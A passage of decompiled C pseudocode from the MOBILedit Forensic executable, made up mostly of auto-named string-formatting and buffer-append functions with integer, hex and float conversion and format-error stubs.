    iVar2 = memcmp(puVar4,"user_0",6);
    if (iVar2 == 0) {
      uVar7 = 1;
      goto LAB_14041d524;
    }
  }
  puVar4 = (undefined8 *)*plVar1;
  if (0x7fffffffffffffff - puVar4[2] < 5) {
                    // WARNING: Subroutine does not return
    FUN_1400e7ad0();
  }
  puVar3 = puVar4;
  if (0xf < (ulonglong)puVar4[3]) {
    puVar3 = (undefined8 *)*puVar4;
  }
  FUN_140434dc0(local_30,(ulonglong)local_38,puVar4,"user_",5,puVar3,puVar4[2]);
  bVar6 = true;
  puVar4 = param_2;
  if (0xf < (ulonglong)param_2[3]) {
    puVar4 = (undefined8 *)*param_2;
  }
  ppppuVar5 = local_30;
  if (0xf < local_18) {
    ppppuVar5 = (undefined8 ****)local_30[0];
  }
  if ((ulonglong)param_2[2] <= local_20) {
    iVar2 = memcmp(ppppuVar5,puVar4,param_2[2]);
    if (iVar2 == 0) {
      uVar7 = 1;
      goto LAB_14041d524;
    }
  }
  uVar7 = 0;
LAB_14041d524:
  if ((bVar6) && (0xf < local_18)) {
    ppppuVar5 = (undefined8 ****)local_30[0];
    if ((0xfff < local_18 + 1) &&
       (ppppuVar5 = (undefined8 ****)local_30[0][-1],
       0x1f < (ulonglong)((longlong)local_30[0] + (-8 - (longlong)ppppuVar5)))) {
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    thunk_FUN_140e3676c(ppppuVar5);
  }
  return uVar7;
}


/* [VA: 0x14041d5e0 | MOBILeditForensic.exe.c:675839] */
undefined8 *
FUN_14041d5e0(undefined8 param_1,undefined8 *param_2,longlong *param_3,longlong *param_4)

{
  int *piVar1;
  int *piVar2;
  
  piVar2 = *(int **)*param_3;
  piVar1 = (int *)((undefined8 *)*param_3)[1];
  *param_2 = piVar2;
  piVar2 = FUN_140421ca0(piVar2,piVar1,param_4);
  *param_2 = piVar2;
  return param_2;
}


/* [VA: 0x14041d6d0 | MOBILeditForensic.exe.c:675856] */
void FUN_14041d6d0(longlong *param_1,undefined8 *param_2)

{
  FUN_140293c50((undefined8 *)*param_1,param_2);
  *(undefined1 *)(*param_1 + 0x20) = 2;
  return;
}


/* [VA: 0x14041d710 | MOBILeditForensic.exe.c:675866] */
undefined8 *
FUN_14041d710(undefined8 param_1,undefined8 *param_2,undefined8 *param_3,undefined8 *param_4)

{
  undefined1 uVar1;
  undefined1 *puVar2;
  undefined1 *puVar3;
  
  puVar3 = (undefined1 *)*param_3;
  puVar2 = puVar3 + param_3[1];
  for (; puVar3 != puVar2; puVar3 = puVar3 + 1) {
    uVar1 = *puVar3;
    if ((ulonglong)param_4[3] < param_4[2] + 1) {
      (**(code **)*param_4)(param_4);
    }
    *(undefined1 *)(param_4[2] + param_4[1]) = uVar1;
    param_4[2] = param_4[2] + 1;
  }
  *param_2 = puVar3;
  param_2[1] = param_4;
  return param_2;
}


/* [VA: 0x14041d7a0 | MOBILeditForensic.exe.c:675891] */
void FUN_14041d7a0(longlong *param_1,longlong *param_2)

{
  FUN_14041bf80((undefined8 *)*param_1,0,param_2);
  *(undefined1 *)(*param_1 + 0x20) = 3;
  return;
}


/* [VA: 0x14041d810 | MOBILeditForensic.exe.c:675901] */
longlong * FUN_14041d810(longlong *param_1,longlong *param_2,byte param_3)

{
  undefined8 *puVar1;
  byte local_res18 [16];
  byte *local_48;
  undefined8 uStack_40;
  undefined4 local_38;
  undefined1 local_28;
  undefined1 uStack_27;
  undefined1 uStack_26;
  undefined1 uStack_25;
  undefined1 uStack_24;
  undefined1 uStack_23;
  undefined1 uStack_22;
  undefined1 uStack_21;
  char cStack_20;
  undefined1 uStack_1f;
  undefined1 uStack_1e;
  undefined1 uStack_1d;
  undefined1 uStack_1c;
  undefined1 uStack_1b;
  undefined1 uStack_1a;
  undefined1 uStack_19;
  undefined4 local_18;
  
  puVar1 = (undefined8 *)param_1[1];
  local_28 = *(undefined1 *)puVar1;
  uStack_27 = *(undefined1 *)((longlong)puVar1 + 1);
  uStack_26 = *(undefined1 *)((longlong)puVar1 + 2);
  uStack_25 = *(undefined1 *)((longlong)puVar1 + 3);
  uStack_24 = *(undefined1 *)((longlong)puVar1 + 4);
  uStack_23 = *(undefined1 *)((longlong)puVar1 + 5);
  uStack_22 = *(undefined1 *)((longlong)puVar1 + 6);
  uStack_21 = *(undefined1 *)((longlong)puVar1 + 7);
  local_48 = (byte *)*puVar1;
  cStack_20 = *(char *)(puVar1 + 1);
  uStack_1f = *(undefined1 *)((longlong)puVar1 + 9);
  uStack_1e = *(undefined1 *)((longlong)puVar1 + 10);
  uStack_1d = *(undefined1 *)((longlong)puVar1 + 0xb);
  uStack_1c = *(undefined1 *)((longlong)puVar1 + 0xc);
  uStack_1b = *(undefined1 *)((longlong)puVar1 + 0xd);
  uStack_1a = *(undefined1 *)((longlong)puVar1 + 0xe);
  uStack_19 = *(undefined1 *)((longlong)puVar1 + 0xf);
  uStack_40 = puVar1[1];
  local_38 = *(undefined4 *)(puVar1 + 2);
  puVar1 = *(undefined8 **)*param_1;
  local_res18[0] = param_3;
  local_18 = local_38;
  if ((cStack_20 != '\0') && (cStack_20 != 'c')) {
    FUN_14042c900(param_2,puVar1,param_3,(int *)&local_48,((undefined8 *)*param_1)[3]);
    return param_2;
  }
  local_48 = local_res18;
  uStack_40 = 1;
  FUN_140423f80(param_2,puVar1,(longlong *)&local_48,(int *)&local_28);
  return param_2;
}


/* [VA: 0x14041d8c0 | MOBILeditForensic.exe.c:675962] */
longlong * FUN_14041d8c0(longlong *param_1,longlong *param_2,undefined1 param_3)

{
  undefined8 *puVar1;
  longlong lVar2;
  longlong lVar3;
  
  puVar1 = (undefined8 *)*param_1;
  if ((ulonglong)puVar1[3] < puVar1[2] + 1) {
    (**(code **)*puVar1)(puVar1);
  }
  lVar2 = puVar1[2];
  lVar3 = puVar1[1];
  *param_2 = (longlong)puVar1;
  *(undefined1 *)(lVar3 + lVar2) = param_3;
  puVar1[2] = puVar1[2] + 1;
  return param_2;
}


/* [VA: 0x14041d920 | MOBILeditForensic.exe.c:675983] */
void FUN_14041d920(void)

{
                    // WARNING: Subroutine does not return
  FUN_14043e170("Precision is not an integer.");
}


/* [VA: 0x14041d940 | MOBILeditForensic.exe.c:675992] */
void FUN_14041d940(void)

{
                    // WARNING: Subroutine does not return
  FUN_14043e170("Width is not an integer.");
}


/* [VA: 0x14041d960 | MOBILeditForensic.exe.c:676001] */
undefined8 *
FUN_14041d960(undefined8 param_1,undefined8 *param_2,undefined8 *param_3,longlong param_4,
             undefined1 *param_5)

{
  undefined1 uVar1;
  
  if (param_4 < 1) {
    *param_2 = param_3;
    return param_2;
  }
  do {
    uVar1 = *param_5;
    if ((ulonglong)param_3[3] < param_3[2] + 1) {
      (**(code **)*param_3)(param_3);
    }
    param_4 = param_4 + -1;
    *(undefined1 *)(param_3[2] + param_3[1]) = uVar1;
    param_3[2] = param_3[2] + 1;
  } while (0 < param_4);
  *param_2 = param_3;
  return param_2;
}


/* [VA: 0x14041da00 | MOBILeditForensic.exe.c:676027] */
longlong * FUN_14041da00(longlong *param_1,longlong *param_2,uint param_3)

{
  undefined8 *puVar1;
  undefined8 local_28;
  undefined8 uStack_20;
  undefined4 local_18;
  
  puVar1 = (undefined8 *)param_1[1];
  local_28 = *puVar1;
  uStack_20 = puVar1[1];
  local_18 = *(undefined4 *)(puVar1 + 2);
  FUN_14042cdb0(param_2,*(undefined8 **)*param_1,param_3,(int *)&local_28,
                ((undefined8 *)*param_1)[3]);
  return param_2;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x14041da50 | MOBILeditForensic.exe.c:676048] */
longlong * FUN_14041da50(longlong *param_1,longlong *param_2,uint param_3)

{
  undefined1 uVar1;
  undefined8 *puVar2;
  ulonglong uVar3;
  undefined1 *puVar4;
  size_t _Size;
  undefined1 *puVar5;
  ulonglong uVar6;
  ulonglong *_Src;
  undefined1 auStack_78 [32];
  undefined1 local_58 [24];
  undefined1 local_40 [31];
  undefined1 local_21;
  ulonglong local_20;
  
  local_20 = DAT_143526600 ^ (ulonglong)auStack_78;
  puVar2 = (undefined8 *)*param_1;
  puVar4 = local_58;
  if ((int)param_3 < 0) {
    local_58[0] = 0x2d;
    puVar4 = local_58 + 1;
  }
  _Src = &local_20;
  uVar6 = (ulonglong)-param_3;
  if (-1 < (int)param_3) {
    uVar6 = (ulonglong)param_3;
  }
  do {
    _Src = (ulonglong *)((longlong)_Src + -1);
    uVar3 = uVar6 / 10;
    *(char *)_Src = (char)uVar6 + (char)uVar3 * -10 + '0';
    uVar6 = uVar3;
  } while ((int)uVar3 != 0);
  _Size = (longlong)&local_20 - (longlong)_Src;
  if ((longlong)(local_40 + -(longlong)puVar4) < (longlong)_Size) {
    puVar4 = local_40;
    puVar5 = local_58;
  }
  else {
    memcpy(puVar4,_Src,_Size);
    puVar4 = puVar4 + _Size;
    puVar5 = local_58;
    if (local_58 == puVar4) goto LAB_14041db51;
  }
  do {
    uVar1 = *puVar5;
    if ((ulonglong)puVar2[3] < puVar2[2] + 1) {
      (**(code **)*puVar2)(puVar2);
    }
    puVar5 = puVar5 + 1;
    *(undefined1 *)(puVar2[2] + puVar2[1]) = uVar1;
    puVar2[2] = puVar2[2] + 1;
  } while (puVar5 != puVar4);
LAB_14041db51:
  *param_2 = (longlong)puVar2;
  return param_2;
}


/* [VA: 0x14041db80 | MOBILeditForensic.exe.c:676110] */
longlong FUN_14041db80(undefined8 param_1,int param_2)

{
  if (-1 < param_2) {
    return (longlong)param_2;
  }
                    // WARNING: Subroutine does not return
  FUN_14043e170("Negative precision.");
}


/* [VA: 0x14041dba0 | MOBILeditForensic.exe.c:676122] */
longlong FUN_14041dba0(undefined8 param_1,int param_2)

{
  if (-1 < param_2) {
    return (longlong)param_2;
  }
                    // WARNING: Subroutine does not return
  FUN_14043e170("Negative width.");
}


/* [VA: 0x14041dbc0 | MOBILeditForensic.exe.c:676134] */
longlong * FUN_14041dbc0(longlong *param_1,longlong *param_2,uint param_3)

{
  undefined8 *puVar1;
  undefined8 local_28;
  undefined8 uStack_20;
  undefined4 local_18;
  
  puVar1 = (undefined8 *)param_1[1];
  local_28 = *puVar1;
  uStack_20 = puVar1[1];
  local_18 = *(undefined4 *)(puVar1 + 2);
  FUN_14042d260(param_2,*(undefined8 **)*param_1,param_3,(int *)&local_28,
                ((undefined8 *)*param_1)[3]);
  return param_2;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x14041dc10 | MOBILeditForensic.exe.c:676155] */
longlong * FUN_14041dc10(longlong *param_1,longlong *param_2,ulonglong param_3)

{
  undefined1 uVar1;
  undefined8 *puVar2;
  ulonglong uVar3;
  undefined1 *puVar4;
  size_t _Size;
  undefined1 *puVar5;
  ulonglong *_Src;
  undefined1 auStack_78 [32];
  undefined1 local_58 [24];
  undefined1 local_40 [31];
  undefined1 local_21;
  ulonglong local_20;
  
  local_20 = DAT_143526600 ^ (ulonglong)auStack_78;
  puVar2 = (undefined8 *)*param_1;
  _Src = &local_20;
  do {
    _Src = (ulonglong *)((longlong)_Src + -1);
    uVar3 = (param_3 & 0xffffffff) / 10;
    *(char *)_Src = (char)param_3 + (char)uVar3 * -10 + '0';
    param_3 = uVar3;
  } while ((int)uVar3 != 0);
  _Size = (longlong)&local_20 - (longlong)_Src;
  if ((longlong)_Size < 0x19) {
    memcpy(local_58,_Src,_Size);
    puVar4 = local_58 + _Size;
    if (local_58 == puVar4) goto LAB_14041dcf9;
  }
  else {
    puVar4 = local_40;
  }
  puVar5 = local_58;
  do {
    uVar1 = *puVar5;
    if ((ulonglong)puVar2[3] < puVar2[2] + 1) {
      (**(code **)*puVar2)(puVar2);
    }
    puVar5 = puVar5 + 1;
    *(undefined1 *)(puVar2[2] + puVar2[1]) = uVar1;
    puVar2[2] = puVar2[2] + 1;
  } while (puVar5 != puVar4);
LAB_14041dcf9:
  *param_2 = (longlong)puVar2;
  return param_2;
}


/* [VA: 0x14041dd40 | MOBILeditForensic.exe.c:676206] */
longlong * FUN_14041dd40(longlong *param_1,longlong *param_2,float param_3)

{
  FUN_140424890(param_2,*(undefined8 **)*param_1,param_3,(int *)param_1[1],
                ((undefined8 *)*param_1)[3]);
  return param_2;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x14041dd70 | MOBILeditForensic.exe.c:676218] */
longlong * FUN_14041dd70(longlong *param_1,longlong *param_2,float param_3)

{
  char cVar1;
  undefined8 *puVar2;
  int iVar3;
  longlong *plVar4;
  char *pcVar5;
  char *pcVar6;
  undefined1 auStack_88 [32];
  longlong local_68 [2];
  char local_58 [24];
  ulonglong local_40 [3];
  
  local_40[0] = DAT_143526600 ^ (ulonglong)auStack_88;
  puVar2 = (undefined8 *)*param_1;
  if (NAN(param_3)) {
    iVar3 = _fdsign(param_3);
    pcVar6 = local_58;
    if (iVar3 != 0) {
      local_58[0] = '-';
      pcVar6 = local_58 + 1;
    }
    pcVar6[0] = 'n';
    pcVar6[1] = 'a';
    pcVar5 = pcVar6 + 3;
    pcVar6[2] = 'n';
    if (pcVar5 != local_58) goto LAB_14041ddfe;
  }
  plVar4 = FUN_140447510(local_68,local_58,(char *)local_40,(uint)param_3);
  pcVar5 = (char *)*plVar4;
LAB_14041ddfe:
  for (pcVar6 = local_58; pcVar6 != pcVar5; pcVar6 = pcVar6 + 1) {
    cVar1 = *pcVar6;
    if ((ulonglong)puVar2[3] < puVar2[2] + 1) {
      (**(code **)*puVar2)(puVar2);
    }
    *(char *)(puVar2[2] + puVar2[1]) = cVar1;
    puVar2[2] = puVar2[2] + 1;
  }
  *param_2 = (longlong)puVar2;
  return param_2;
}


/* [VA: 0x14041de80 | MOBILeditForensic.exe.c:676264] */
void FUN_14041de80(void)

{
                    // WARNING: Subroutine does not return
  FUN_14043e170("Precision is not an integer.");
}


/* [VA: 0x14041dea0 | MOBILeditForensic.exe.c:676273] */
void FUN_14041dea0(void)

{
                    // WARNING: Subroutine does not return
  FUN_14043e170("Width is not an integer.");
}


/* [VA: 0x14041dec0 | MOBILeditForensic.exe.c:676282] */
longlong * FUN_14041dec0(longlong *param_1,longlong *param_2,double param_3)

{
  FUN_1404252b0(param_2,*(undefined8 **)*param_1,param_3,(int *)param_1[1],
                ((undefined8 *)*param_1)[3]);
  return param_2;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x14041def0 | MOBILeditForensic.exe.c:676294] */
longlong * FUN_14041def0(longlong *param_1,longlong *param_2,double param_3)

{
  char cVar1;
  undefined8 *puVar2;
  int iVar3;
  char *pcVar4;
  char *pcVar5;
  undefined1 auStack_98 [32];
  undefined4 local_78;
  undefined4 local_70;
  char *local_68 [2];
  char local_58 [24];
  ulonglong local_40 [3];
  
  local_40[0] = DAT_143526600 ^ (ulonglong)auStack_98;
  puVar2 = (undefined8 *)*param_1;
  if (NAN(param_3)) {
    iVar3 = _dsign(SUB84(param_3,0));
    pcVar5 = local_58;
    if (iVar3 != 0) {
      local_58[0] = '-';
      pcVar5 = local_58 + 1;
    }
    pcVar5[0] = 'n';
    pcVar5[1] = 'a';
    pcVar5[2] = 'n';
    pcVar4 = pcVar5 + 3;
    if (pcVar5 + 3 != local_58) goto LAB_14041df8b;
  }
  local_70 = 0;
  local_78 = 0;
  FUN_1404227c0((longlong *)local_68,local_58,(char *)local_40);
  pcVar4 = local_68[0];
LAB_14041df8b:
  for (pcVar5 = local_58; pcVar5 != pcVar4; pcVar5 = pcVar5 + 1) {
    cVar1 = *pcVar5;
    if ((ulonglong)puVar2[3] < puVar2[2] + 1) {
      (**(code **)*puVar2)(puVar2);
    }
    *(char *)(puVar2[2] + puVar2[1]) = cVar1;
    puVar2[2] = puVar2[2] + 1;
  }
  *param_2 = (longlong)puVar2;
  return param_2;
}


/* [VA: 0x14041e010 | MOBILeditForensic.exe.c:676343] */
void FUN_14041e010(void)

{
                    // WARNING: Subroutine does not return
  FUN_14043e170("Precision is not an integer.");
}


/* [VA: 0x14041e030 | MOBILeditForensic.exe.c:676352] */
void FUN_14041e030(void)

{
                    // WARNING: Subroutine does not return
  FUN_14043e170("Width is not an integer.");
}


/* [VA: 0x14041e050 | MOBILeditForensic.exe.c:676361] */
longlong * FUN_14041e050(longlong *param_1,longlong *param_2,double param_3)

{
  FUN_140425ad0(param_2,*(undefined8 **)*param_1,param_3,(int *)param_1[1],
                ((undefined8 *)*param_1)[3]);
  return param_2;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x14041e080 | MOBILeditForensic.exe.c:676373] */
longlong * FUN_14041e080(longlong *param_1,longlong *param_2,double param_3)

{
  char cVar1;
  undefined8 *puVar2;
  int iVar3;
  char *pcVar4;
  char *pcVar5;
  undefined1 auStack_98 [32];
  undefined4 local_78;
  undefined4 local_70;
  char *local_68 [2];
  char local_58 [24];
  ulonglong local_40 [3];
  
  local_40[0] = DAT_143526600 ^ (ulonglong)auStack_98;
  puVar2 = (undefined8 *)*param_1;
  if (NAN(param_3)) {
    iVar3 = _ldsign(SUB84(param_3,0));
    pcVar5 = local_58;
    if (iVar3 != 0) {
      local_58[0] = '-';
      pcVar5 = local_58 + 1;
    }
    pcVar5[0] = 'n';
    pcVar5[1] = 'a';
    pcVar5[2] = 'n';
    pcVar4 = pcVar5 + 3;
    if (pcVar5 + 3 != local_58) goto LAB_14041e11b;
  }
  local_70 = 0;
  local_78 = 0;
  FUN_1404227c0((longlong *)local_68,local_58,(char *)local_40);
  pcVar4 = local_68[0];
LAB_14041e11b:
  for (pcVar5 = local_58; pcVar5 != pcVar4; pcVar5 = pcVar5 + 1) {
    cVar1 = *pcVar5;
    if ((ulonglong)puVar2[3] < puVar2[2] + 1) {
      (**(code **)*puVar2)(puVar2);
    }
    *(char *)(puVar2[2] + puVar2[1]) = cVar1;
    puVar2[2] = puVar2[2] + 1;
  }
  *param_2 = (longlong)puVar2;
  return param_2;
}


/* [VA: 0x14041e1a0 | MOBILeditForensic.exe.c:676422] */
void FUN_14041e1a0(void)

{
                    // WARNING: Subroutine does not return
  FUN_14043e170("Precision is not an integer.");
}


/* [VA: 0x14041e1c0 | MOBILeditForensic.exe.c:676431] */
void FUN_14041e1c0(void)

{
                    // WARNING: Subroutine does not return
  FUN_14043e170("Width is not an integer.");
}


/* [VA: 0x14041e1e0 | MOBILeditForensic.exe.c:676440] */
undefined8 *
FUN_14041e1e0(undefined8 param_1,undefined8 *param_2,undefined1 *param_3,undefined1 *param_4,
             undefined8 *param_5)

{
  undefined1 uVar1;
  
  for (; param_3 != param_4; param_3 = param_3 + 1) {
    uVar1 = *param_3;
    if ((ulonglong)param_5[3] < param_5[2] + 1) {
      (**(code **)*param_5)(param_5);
    }
    *(undefined1 *)(param_5[2] + param_5[1]) = uVar1;
    param_5[2] = param_5[2] + 1;
  }
  *param_2 = param_3;
  param_2[1] = param_5;
  return param_2;
}


/* [VA: 0x14041e270 | MOBILeditForensic.exe.c:676462] */
undefined8 * FUN_14041e270(undefined8 *param_1,undefined8 *param_2,longlong param_3)

{
  longlong local_18;
  longlong lStack_10;
  
  lStack_10 = -1;
  do {
    lStack_10 = lStack_10 + 1;
  } while (*(char *)(param_3 + lStack_10) != '\0');
  local_18 = param_3;
  FUN_140423f80(param_2,*(undefined8 **)*param_1,&local_18,(int *)param_1[1]);
  return param_2;
}


/* [VA: 0x14041e2d0 | MOBILeditForensic.exe.c:676479] */
longlong * FUN_14041e2d0(longlong *param_1,longlong *param_2,char *param_3)

{
  char cVar1;
  undefined8 *puVar2;
  
  puVar2 = (undefined8 *)*param_1;
  if (param_3 != (char *)0x0) {
    cVar1 = *param_3;
    while (cVar1 != '\0') {
      cVar1 = *param_3;
      param_3 = param_3 + 1;
      if ((ulonglong)puVar2[3] < puVar2[2] + 1) {
        (**(code **)*puVar2)(puVar2);
      }
      *(char *)(puVar2[1] + puVar2[2]) = cVar1;
      puVar2[2] = puVar2[2] + 1;
      cVar1 = *param_3;
    }
    *param_2 = (longlong)puVar2;
    return param_2;
  }
                    // WARNING: Subroutine does not return
  FUN_14043e170("String pointer is null.");
}


/* [VA: 0x14041e360 | MOBILeditForensic.exe.c:676507] */
void FUN_14041e360(void)

{
                    // WARNING: Subroutine does not return
  FUN_14043e170("Precision is not an integer.");
}


/* [VA: 0x14041e380 | MOBILeditForensic.exe.c:676516] */
void FUN_14041e380(void)

{
                    // WARNING: Subroutine does not return
  FUN_14043e170("Width is not an integer.");
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x14041e3a0 | MOBILeditForensic.exe.c:676527] */
longlong * FUN_14041e3a0(undefined8 *param_1,longlong *param_2,ulonglong param_3)

{
  undefined8 *puVar1;
  uint uVar2;
  char *pcVar3;
  ulonglong *_Src;
  size_t _Size;
  undefined1 auStackY_f8 [32];
  undefined1 local_c8 [4];
  undefined2 local_c4 [2];
  int local_c0 [2];
  char *local_b8;
  undefined8 uStack_b0;
  undefined2 *local_a8;
  undefined1 *local_a0;
  int *local_98;
  int *local_90;
  char *local_88;
  char **local_80;
  char local_78 [16];
  char local_68 [63];
  undefined1 local_29;
  ulonglong local_28 [2];
  
  local_28[0] = DAT_143526600 ^ (ulonglong)auStackY_f8;
  local_90 = (int *)param_1[1];
  _Src = local_28;
  puVar1 = *(undefined8 **)*param_1;
  do {
    _Src = (ulonglong *)((longlong)_Src + -1);
    uVar2 = (uint)param_3;
    param_3 = param_3 >> 4;
    *(char *)_Src = "0123456789abcdefghijklmnopqrstuvwxyz"[uVar2 & 0xf];
  } while (param_3 != 0);
  _Size = (longlong)local_28 - (longlong)_Src;
  if ((longlong)_Size < 0x11) {
    memcpy(local_78,_Src,_Size);
    uStack_b0 = (ulonglong)uStack_b0._4_4_ << 0x20;
    local_b8 = local_78 + _Size;
  }
  else {
    local_b8 = local_68;
    uStack_b0 = CONCAT44(uStack_b0._4_4_,0x84);
  }
  local_c0[0] = ((int)local_b8 - (int)local_78) + 2;
  local_c4[0] = 0x7830;
  if ((char)local_90[2] == 'P') {
    local_c4[0] = 0x5830;
    for (pcVar3 = local_78; pcVar3 != local_b8; pcVar3 = pcVar3 + 1) {
      if ((byte)(*pcVar3 + 0x9fU) < 0x1a) {
        *pcVar3 = *pcVar3 + -0x20;
      }
    }
  }
  if ((*(char *)((longlong)local_90 + 0xd) == '\0') || (*(char *)((longlong)local_90 + 9) != '\0'))
  {
    local_a8 = local_c4;
    local_c8[0] = 0;
    local_a0 = local_c8;
    local_98 = local_c0;
    local_88 = local_78;
    local_80 = &local_b8;
    FUN_14042ba50(param_2,puVar1,local_c0[0],local_90,'\x02',&local_a8);
  }
  else {
    local_a8 = local_c4;
    local_c8[0] = 1;
    local_a0 = local_c8;
    local_98 = local_c0;
    local_88 = local_78;
    local_80 = &local_b8;
    FUN_140438130(&local_a8,param_2,puVar1);
  }
  return param_2;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x14041e550 | MOBILeditForensic.exe.c:676608] */
longlong * FUN_14041e550(longlong *param_1,longlong *param_2,ulonglong param_3)

{
  undefined1 uVar1;
  undefined8 *puVar2;
  uint uVar3;
  ulonglong *_Src;
  longlong lVar4;
  undefined1 *puVar5;
  size_t _Size;
  undefined1 *puVar6;
  undefined8 uStack_b0;
  undefined1 auStack_a8 [32];
  undefined1 local_88 [24];
  undefined1 local_70 [71];
  undefined1 local_29;
  ulonglong local_28 [2];
  
  local_28[0] = DAT_143526600 ^ (ulonglong)auStack_a8;
  puVar2 = (undefined8 *)*param_1;
  _Src = local_28;
  do {
    _Src = (ulonglong *)((longlong)_Src + -1);
    uVar3 = (uint)param_3;
    param_3 = param_3 >> 4;
    *(char *)_Src = "0123456789abcdefghijklmnopqrstuvwxyz"[uVar3 & 0xf];
  } while (param_3 != 0);
  _Size = (longlong)local_28 - (longlong)_Src;
  if ((longlong)_Size < 0x19) {
    uStack_b0 = 0x14041e5cd;
    memcpy(local_88,_Src,_Size);
    puVar5 = local_88 + _Size;
  }
  else {
    puVar5 = local_70;
  }
  if ((ulonglong)puVar2[3] < puVar2[2] + 1) {
    uStack_b0 = 0x14041e5ea;
    (**(code **)*puVar2)(puVar2);
  }
  *(undefined1 *)(puVar2[1] + puVar2[2]) = 0x30;
  puVar2[2] = puVar2[2] + 1;
  if ((ulonglong)puVar2[3] < puVar2[2] + 1) {
    uStack_b0 = 0x14041e60f;
    (**(code **)*puVar2)(puVar2);
  }
  *(undefined1 *)(puVar2[2] + puVar2[1]) = 0x78;
  lVar4 = puVar2[2] + 1;
  puVar2[2] = lVar4;
  for (puVar6 = local_88; puVar6 != puVar5; puVar6 = puVar6 + 1) {
    uVar1 = *puVar6;
    if ((ulonglong)puVar2[3] < lVar4 + 1U) {
      uStack_b0 = 0x14041e654;
      (**(code **)*puVar2)(puVar2);
    }
    *(undefined1 *)(puVar2[2] + puVar2[1]) = uVar1;
    puVar2[2] = puVar2[2] + 1;
    lVar4 = puVar2[2];
  }
  *param_2 = (longlong)puVar2;
  return param_2;
}


/* [VA: 0x14041e6b0 | MOBILeditForensic.exe.c:676673] */
void FUN_14041e6b0(void)

{
                    // WARNING: Subroutine does not return
  FUN_14043e170("Precision is not an integer.");
}


/* [VA: 0x14041e6d0 | MOBILeditForensic.exe.c:676682] */
void FUN_14041e6d0(void)

{
                    // WARNING: Subroutine does not return
  FUN_14043e170("Width is not an integer.");
}


/* [VA: 0x14041e720 | MOBILeditForensic.exe.c:676691] */
void FUN_14041e720(undefined8 param_1,longlong *param_2)

{
  void *pvVar1;
  void *pvVar2;
  
  if (0xf < (ulonglong)param_2[3]) {
    pvVar1 = (void *)*param_2;
    pvVar2 = pvVar1;
    if ((0xfff < param_2[3] + 1U) &&
       (pvVar2 = *(void **)((longlong)pvVar1 + -8),
       0x1f < (ulonglong)((longlong)pvVar1 + (-8 - (longlong)pvVar2)))) {
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    thunk_FUN_140e3676c(pvVar2);
  }
  param_2[2] = 0;
  param_2[3] = 0xf;
  *(undefined1 *)param_2 = 0;
  return;
}


/* [VA: 0x14041e780 | MOBILeditForensic.exe.c:676716] */
void FUN_14041e780(undefined8 param_1,longlong *param_2)

{
  void *pvVar1;
  void *pvVar2;
  
  pvVar1 = (void *)*param_2;
  if (pvVar1 != (void *)0x0) {
    pvVar2 = pvVar1;
    if ((0xfff < (ulonglong)(param_2[2] - (longlong)pvVar1)) &&
       (pvVar2 = *(void **)((longlong)pvVar1 + -8),
       0x1f < (ulonglong)((longlong)pvVar1 + (-8 - (longlong)pvVar2)))) {
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    thunk_FUN_140e3676c(pvVar2);
    *param_2 = 0;
    param_2[1] = 0;
    param_2[2] = 0;
  }
  return;
}


/* [VA: 0x14041e810 | MOBILeditForensic.exe.c:676741] */
void FUN_14041e810(void)

{
                    // WARNING: Subroutine does not return
  FUN_14043e170("Precision is not an integer.");
}


/* [VA: 0x14041e830 | MOBILeditForensic.exe.c:676750] */
void FUN_14041e830(void)

{
                    // WARNING: Subroutine does not return
  FUN_14043e170("Width is not an integer.");
}


/* [VA: 0x14041e860 | MOBILeditForensic.exe.c:676759] */
undefined8 *
FUN_14041e860(undefined8 param_1,undefined8 *param_2,int *param_3,int *param_4,longlong *param_5)

{
  int *piVar1;
  
  piVar1 = FUN_140421ca0(param_3,param_4,param_5);
  *param_2 = piVar1;
  return param_2;
}


/* [VA: 0x14041e890 | MOBILeditForensic.exe.c:676772] */
undefined8 * FUN_14041e890(undefined8 *param_1,undefined8 *param_2,longlong *param_3)

{
  longlong local_18;
  longlong lStack_10;
  
  local_18 = *param_3;
  lStack_10 = param_3[1];
  FUN_140423f80(param_2,*(undefined8 **)*param_1,&local_18,(int *)param_1[1]);
  return param_2;
}


/* [VA: 0x14041e8d0 | MOBILeditForensic.exe.c:676786] */
longlong * FUN_14041e8d0(longlong *param_1,longlong *param_2,undefined8 *param_3)

{
  undefined1 uVar1;
  undefined8 *puVar2;
  undefined1 *puVar3;
  undefined1 *puVar4;
  
  puVar4 = (undefined1 *)*param_3;
  puVar2 = (undefined8 *)*param_1;
  puVar3 = puVar4 + param_3[1];
  if (puVar4 == puVar3) {
    *param_2 = (longlong)puVar2;
  }
  else {
    do {
      uVar1 = *puVar4;
      if ((ulonglong)puVar2[3] < puVar2[2] + 1) {
        (**(code **)*puVar2)(puVar2);
      }
      puVar4 = puVar4 + 1;
      *(undefined1 *)(puVar2[2] + puVar2[1]) = uVar1;
      puVar2[2] = puVar2[2] + 1;
    } while (puVar4 != puVar3);
    *param_2 = (longlong)puVar2;
  }
  return param_2;
}


/* [VA: 0x14041e960 | MOBILeditForensic.exe.c:676817] */
void FUN_14041e960(void)

{
                    // WARNING: Subroutine does not return
  FUN_14043e170("Precision is not an integer.");
}


/* [VA: 0x14041e980 | MOBILeditForensic.exe.c:676826] */
void FUN_14041e980(void)

{
                    // WARNING: Subroutine does not return
  FUN_14043e170("Width is not an integer.");
}


/* [VA: 0x14041e9a0 | MOBILeditForensic.exe.c:676835] */
void FUN_14041e9a0(void)

{
                    // WARNING: Subroutine does not return
  FUN_14043e170("Precision is not an integer.");
}


/* [VA: 0x14041e9c0 | MOBILeditForensic.exe.c:676844] */
void FUN_14041e9c0(void)

{
                    // WARNING: Subroutine does not return
  FUN_14043e170("Width is not an integer.");
}


/* [VA: 0x14041e9e0 | MOBILeditForensic.exe.c:676853] */
longlong * FUN_14041e9e0(longlong *param_1,longlong *param_2,ulonglong param_3)

{
  undefined8 *puVar1;
  undefined8 local_28;
